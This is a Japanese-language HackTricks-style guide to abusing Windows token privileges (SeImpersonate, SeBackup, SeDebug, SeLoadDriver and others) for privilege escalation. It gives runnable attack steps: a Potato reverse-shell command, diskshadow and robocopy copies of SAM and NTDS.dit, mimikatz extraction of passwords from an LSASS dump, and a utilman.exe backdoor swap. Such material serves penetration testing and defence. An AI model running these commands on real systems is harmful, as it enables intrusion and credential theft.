# <span class="translation-source-anchor" id="abusing-tokens"></span>トークンの悪用

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>トークン

**Windows アクセストークンについてよく知らない場合は**、続ける前にこのページを読んでください：


{{#ref}}
access-tokens.md
{{#endref}}

**すでに保持しているトークンを悪用して、権限を昇格できる場合があります。**

### SeImpersonatePrivilege

この特権を持つプロセスは、トークンへのハンドルを取得できる場合、そのトークンを偽装できます（ただし、作成はできません）。Windows サービス（DCOM）にエクスプロイトに対する NTLM 認証を実行させることで、特権トークンを取得できます。これにより、後続のプロセスを SYSTEM 権限で実行できます。<sup>[[2]](#references)</sup> この手法は、[JuicyPotato](https://github.com/ohpe/juicy-potato) などのツールで悪用できます。[RogueWinRM](https://github.com/antonioCoco/RogueWinRM)（WinRM が無効になっている必要があります）、[SweetPotato](https://github.com/CCob/SweetPotato)、および [PrintSpoofer](https://github.com/itm4n/PrintSpoofer)。

ループバック限定の Web アプリケーションでは、ローカルユーザーが、より高い権限の ID で呼び出し元が指定した URL にリクエストを送る認証済みエンドポイントにアクセスできる場合、別の強制認証の手掛かりになる可能性があります。エンドポイントの認可と URL 制限、実際のアウトバウンドクライアントの ID と認証動作、そしてそのクライアントが低権限ユーザーの制御下にあるリスナーに到達できるかを確認してください。`SeImpersonatePrivilege` が有効であること、IIS リスナーがあること、あるいは URL フェッチ用パラメーターがあることだけでは、特権トークンや権限昇格経路が存在するとは言えません。この確認は受動的に行い、列挙中に強制認証リクエストを送信しないでください。Microsoft の[クライアント偽装](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation)および[IIS アプリケーションプール ID](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)のドキュメントを参照してください。

最新のオペレーター向けメモ：

- **JuicyPotato は旧式です**。Windows 10 1809 以降／Server 2019 以降では、到達可能な RPC/COM インターフェイスに応じて、**GodPotato**、**SigmaPotato**、**PrintNotifyPotato**、**RoguePotato**、**SharpEfsPotato/EfsPotato**、または **PrintSpoofer** を優先してください。どれを使うかは、まだ到達可能な RPC/COM インターフェイスによって異なります。
- **`LOCAL SERVICE`** または **`NETWORK SERVICE`** として実行されるサービスを侵害し、`whoami /priv` の結果に `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege` を持たない**フィルター済みトークン**が表示された場合は、まずアカウントの**既定の特権セット**を復元し（たとえば **FullPowers** を使用）、その後 Potato 系ツールを再試行してください。<sup>[[3]](#references)</sup>
- 新しいフォークの中には、元のツールよりオペレーターにとって使いやすいものもあります。たとえば、**SigmaPotato** はリフレクション／メモリ内実行と最新の Windows への互換性を追加し、**PrintNotifyPotato** は PrintNotify COM サービスを悪用するため、従来の Spooler 経路が無効な場合によく役立ちます。

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

これは **SeImpersonatePrivilege** と非常によく似ており、特権トークンを取得するために**同じ方法**を使用します。\
次に、この特権を使うと、新規または一時停止中のプロセスに**プライマリトークンを割り当てる**ことができます。特権を持つ偽装トークンから、プライマリトークンを派生させることができます（DuplicateTokenEx）。\
このトークンを使うと、「CreateProcessAsUser」で**新しいプロセス**を作成するか、プロセスを一時停止状態で作成して**トークンを設定**できます（一般に、実行中のプロセスのプライマリ トークンは変更できません）。<sup>[[2]](#references)</sup>

### SeTcbPrivilege

このトークンを有効にすると、資格情報を知らなくても「**KERB_S4U_LOGON**」を使って任意のユーザーの**偽装トークン**を取得し、トークンに**任意のグループ**（Administrators）を追加できます。トークンの**整合性レベル**を「**中**」に設定し、このトークンを**現在のスレッド**に割り当てます（SetThreadToken）。<sup>[[2]](#references)</sup>

### SeBackupPrivilege

この特権により、システムは任意のファイルに対する**すべての読み取りアクセス**を許可するようになります（読み取り操作に限定）。これは、レジストリからローカル Administrator アカウントの**パスワードハッシュを読み取る**ために利用され、その後、ハッシュを使って「**psexec**」や「**wmiexec**」などのツールを使用できます（Pass-the-Hash 技法）。ただし、この手法は次の2つの条件下では失敗します。Local Administrator アカウントが無効になっている場合、またはリモート接続する Local Administrators から管理者権限を取り除くポリシーが適用されている場合です。<sup>[[2]](#references)</sup>\
実際には、最も信頼性の高い組み込みの手順は通常、**VSS + `robocopy /b`** です。シャドウコピーを作成して公開し、その後、**バックアップ モード**で`SAM`/`SYSTEM`または`NTDS.dit`をコピーします。これによりファイルのACLを回避できます。<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

次の方法で**この特権を悪用**できます。

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- **IppSec**の手順に従う[https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)
- または、次の「**Backup Operators による権限昇格**」のセクションで説明されている方法です。


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

この特権により、ファイルのアクセス制御リスト（ACL）に関係なく、任意のシステムファイルへの**書き込みアクセス**が許可されます。これにより、**サービスの変更**、DLLハイジャックの実行、Image File Execution Optionsを使った**デバッガー**の設定など、さまざまな権限昇格の手段が可能になります。<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilegeは強力な権限であり、特にユーザーがトークンを偽装できる場合に有用ですが、SeImpersonatePrivilegeがない場合にも役立ちます。この機能は、同じユーザーを表し、整合性レベルが現在のプロセスを超えないトークンを偽装できることを前提としています。<sup>[[2]](#references)</sup>

**要点：**

- **SeImpersonatePrivilegeを使わない偽装：** 特定の条件下でトークンを偽装することにより、SeCreateTokenPrivilegeを権限昇格に利用できます。
- **トークン偽装の条件：** 偽装を成功させるには、対象トークンが同じユーザーに属し、整合性レベルが偽装を試みるプロセスの整合性レベル以下である必要があります。
- **偽装トークンの作成と変更：** ユーザーは偽装トークンを作成し、特権グループのSID（セキュリティ識別子）を追加して強化できます。

### SeLoadDriverPrivilege

この特権により、特定の`ImagePath`値と`Type`値を持つレジストリ エントリを作成することで、プロセスは**デバイス ドライバーを読み込み、アンロード**できます。`HKLM`（HKEY_LOCAL_MACHINE）への直接書き込みアクセスは制限されているため、代わりに`HKCU`（HKEY_CURRENT_USER）を使用できます。ただし、カーネルがドライバー構成として`HKCU`のエントリを認識できるようにするには、特定のパスが必要です。<sup>[[2]](#references)</sup>

現在の攻撃でよく使われるのは、**BYOVD**（脆弱なドライバーの持ち込み）です。つまり、**署名済みだが脆弱な**カーネルドライバーを読み込み、そのIOCTLを使って保護機能を無効化するか、カーネルコードの実行に移行します。最近のWindows 11/Serverビルドでは、**Microsoftの脆弱なドライバーのブロックリスト**や**HVCI/メモリ整合性**によって、古い公開手法が使えなくなることがよくあります。そのため、従来の`szkg64.sys`のような例は、もはや常に有効とは限りません。

このパスは`\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`です。ここで`<RID>`は現在のユーザーの相対識別子です。`HKCU`内にこのパス全体を作成し、2つの値を設定する必要があります。<sup>[[2]](#references)</sup>

- `ImagePath`：実行するバイナリのパス
- `Type`：値は`SERVICE_KERNEL_DRIVER`（`0x00000001`）です。

**手順：**

1. 書き込みアクセスが制限されているため、`HKLM`ではなく`HKCU`にアクセスします。
2. `HKCU`内にパス`\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`を作成します。ここで`<RID>`は現在のユーザーの相対識別子を表します。
3. `ImagePath`にバイナリの実行パスを設定します。
4. `Type`に`SERVICE_KERNEL_DRIVER`（`0x00000001`）を設定します。

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

この特権を悪用するその他の方法については、[https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)をご覧ください。

### SeTakeOwnershipPrivilege

これは**SeRestorePrivilege**と似ています。主な機能は、WRITE_OWNERアクセス権を付与することで、明示的な随意アクセス権を必要とせずにプロセスが**オブジェクトの所有権を取得できる**ようにすることです。まず、書き込み対象のレジストリキーの所有権を取得し、その後DACLを変更して書き込み操作を可能にします。<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

この特権を使用すると、他のプロセスを**デバッグ**でき、メモリの読み書きも可能です。この特権を使えば、ほとんどのウイルス対策ソフトやホスト侵入防止ソリューションを回避できる、さまざまなメモリインジェクション手法を利用できます。<sup>[[2]](#references)</sup>

最新のWindowsでは、通常`SeDebugPrivilege`があれば**保護されていないSYSTEMプロセス**を開いてトークンを複製できますが、**LSASS**にアクセスできるとは**限りません**。**RunAsPPL / LSA Protection**が有効な場合、`SeDebugPrivilege`があっても、保護されていないプロセスからLSASSを読み取ったり、LSASSにコードを注入したりすることはできません。その場合は、別の非PPLのSYSTEMプロセスからトークンを盗むか、`procdump`が使えると決めつけずに、PPLバイパスやBYOVDと組み合わせてください。`SeDebugPrivilege`と`SeImpersonatePrivilege`を使ったトークン複製の全手順については、[こちらのページ](sedebug-+-seimpersonate-copy-token.md)をご覧ください。

#### <span class="translation-source-anchor" id="dump-memory"></span>メモリのダンプ

[SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)の[ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump)を使用して、**プロセスのメモリを取得**できます。具体的には、**Local Security Authority Subsystem Service (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** プロセスに該当する場合があります。このプロセスは、ユーザーがシステムへのログインに成功すると、ユーザーの資格情報を保存する役割を担います。

このダンプを mimikatz に読み込ませると、パスワードを取得できます。

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

以前に保存された読み取り可能な LSASS ダンプが、現在のアカウントにライブの保護対象プロセスをキャプチャする権限がなくても、利用可能な場合があります。ダンプファイルや、それと似た名前のアーカイブは、あくまで手掛かりとして扱ってください。アクセス権と内容を確認したうえで、回収した資格情報がまだ有効か、より高い権限のコンテキストを得られるかを評価します。ファイル名だけでは、アーカイブにダンプが含まれていることや、資格情報を再利用できることの証明にはなりません。

#### RCE

`NT SYSTEM` シェルを取得するには、次の方法を使用できます。

- [**SeDebugPrivilegeの悪用（C++）**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**SeDebugPrivilegeの概念実証（C#）**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1（PowerShellスクリプト）**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

この権限（ボリューム保守タスクの実行）は、特権を必要とするボリューム操作を可能にする場合がありますが、それだけで読み取り可能なrawボリュームハンドルや、任意のファイルへのアクセスが保証されるわけではありません。デバイスの ACL、トークンの状態、Windows のバージョン、要求する操作も引き続き関係します。許可されたボリューム制御操作によって、代わりにファイルシステムの ACL が変更されることがあります。これは変更を伴い、ボリューム全体に影響する可能性のある操作です。CA ホストで証明書を悪用するには、使用可能な秘密鍵の素材にもアクセスする必要があります。また、EFS で保護されたファイルの復号には、認可された復号キーまたは回復キーが必要です。詳しい前提条件については、以下を参照してください。<sup>[[5]](#references)</sup>

詳しい手法と緩和策については、こちらを参照してください。

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>特権を確認する

```
whoami /priv
```

**Disabled と表示されるトークン**は通常有効化できるため、_Enabled_ と _Disabled_ の両方の特権を悪用できることがよくあります。

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>すべてのトークンを有効にする

無効になっている特権がある場合は、スクリプト [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) を使ってすべてのトークンを有効にできます。

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

または、この[**投稿**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/)に埋め込まれている**スクリプト**を使用できます。

## <span class="translation-source-anchor" id="table"></span>表

トークンの全権限をまとめたチートシートは[https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin)にあります。以下の概要では、権限を悪用して管理者セッションを取得したり、機密ファイルを読み取ったりする直接的な方法のみを紹介します。<sup>[[1]](#references)</sup>

| 権限                  | 影響      | ツール                    | 実行方法                                                                                                                                                                                                                                                                                                                                     | 備考                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**管理者**_ | サードパーティ製ツール          | _「ユーザーがトークンを偽装し、potato.exe、rottenpotato.exe、juicypotato.exe などのツールを使って権限を昇格し、NT SYSTEM として実行できるようになります」_                                                                                                                                                                                                      | 更新してくださった[Aurélien Chalot](https://twitter.com/Defte_)に感謝します。近いうちに、もっと手順書らしい表現に書き直してみます。                                                                                                                                                                                         |
| **`SeBackup`**             | **脅威**  | _**組み込みコマンド**_ | `robocopy /b`またはSeBackup対応の専用コピー用ヘルパーを使って、機密ファイルを読み取ります。                                                                                                                                                                                                                                                                 | <p>- `SAM`/`SYSTEM`、`SECURITY`、`NTDS.dit`、場合によっては`%WINDIR%\MEMORY.DMP`の取得に適しています。<br><br>- `robocopy`は便利ですが、ロック中または使用中のファイルには、専用のSeBackup対応コマンドレット/APIのほうが柔軟に対応できることがよくあります。</p>                                                                                                   |
| **`SeCreateToken`**        | _**管理者**_ | サードパーティ製ツール          | `NtCreateToken`を使って、ローカル管理者権限を含む任意のトークンを作成します。                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**管理者**_ | **PowerShell**          | **非PPL**のSYSTEMトークンを複製するか、保護されていないプロセスからメモリをダンプします。                                                                                                                                                                                                                                                                 | <p>RunAsPPL/LSA Protectionが有効な場合、LSASSのダンプは一般にブロックされます。</p><p>スクリプトは[FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)にあります。</p>                                                                                                               |
| **`SeImpersonate`**        | _**管理者**_ | サードパーティ製ツール          | **Potato系ツール**や名前付きパイプの偽装を使って、SYSTEMとしてプロセスを起動します（`PrintSpoofer`、`RoguePotato`、`GodPotato`、`SigmaPotato`、`PrintNotifyPotato`など）。                                                                                                                                                                                    | <p>IIS APPPOOL、MSSQL、スケジュールされたタスクなどのサービスアカウント、またはすでに `SeImpersonatePrivilege` を持つコンテキストからの実行が最も実用的です。</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**管理者**_ | サードパーティ製ツール          | <p>1. 署名済みだが脆弱なカーネルドライバーを読み込む（BYOVD）<br>2. ドライバーの IOCTL を使用してカーネルの読み書きを行い、セキュリティツールを無効化するか、SYSTEM に昇格する<br><br>または、この権限を使ってセキュリティ関連ドライバーをアンロードすることもできます。組み込みコマンド <code>fltMC</code> を使用します。例：<code>fltMC sysmondrv</code></p>                     | <p>最新の Windows では、<code>szkg64.sys</code>などの古い公開ドライバーが、脆弱なドライバーのブロックリストや HVCI によってブロックされることが増えています。</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**管理者**_ | **PowerShell**          | <p>1. SeRestore 権限が有効な状態で PowerShell/ISE を起動します。<br>2. <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a> で権限を有効にします）。<br>3. utilman.exe を utilman.old に名前変更します<br>4. cmd.exe を utilman.exe に名前変更します<br>5. コンソールをロックし、Win+U を押します</p> | <p>一部のウイルス対策ソフトウェアで攻撃が検出される場合があります。</p><p>別の方法として、同じ権限を使って「Program Files」に保存されたサービスバイナリを置き換えます</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**管理者**_ | _**組み込みコマンド**_ | <p>1. <code>takeown.exe /f "%windir%\system32"</code><br>2. <code>icacls.exe "%windir%\system32" /grant "%username%":F</code><br>3. cmd.exe を utilman.exe に名前変更します<br>4. コンソールをロックし、Win+U を押します</p>                                                                                                                                       | <p>一部のウイルス対策ソフトウェアで攻撃が検出される場合があります。</p><p>別の方法として、同じ権限を使って「Program Files」に保存されたサービスバイナリを置き換えます。</p>                                                                                                                                                           |
| **`SeTcb`**                | _**管理者**_ | サードパーティ製ツール          | <p>ローカル管理者権限を含むようにトークンを操作します。SeImpersonate が必要な場合があります。</p><p>要検証。</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [gtworek/Priv2Admin - Windows の権限から管理者権限への昇格経路](https://github.com/gtworek/Priv2Admin)
- [2] [LPE におけるトークン権限の悪用](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – 権限を返してくれませんか!？](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy（`/b` バックアップモードではファイル／フォルダーの ACL チェックを回避）](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – ボリュームの保守タスクを実行する（SeManageVolumePrivilege）](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate（SeManageVolumePrivilege → CA キーの窃取 → Golden Certificate）](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
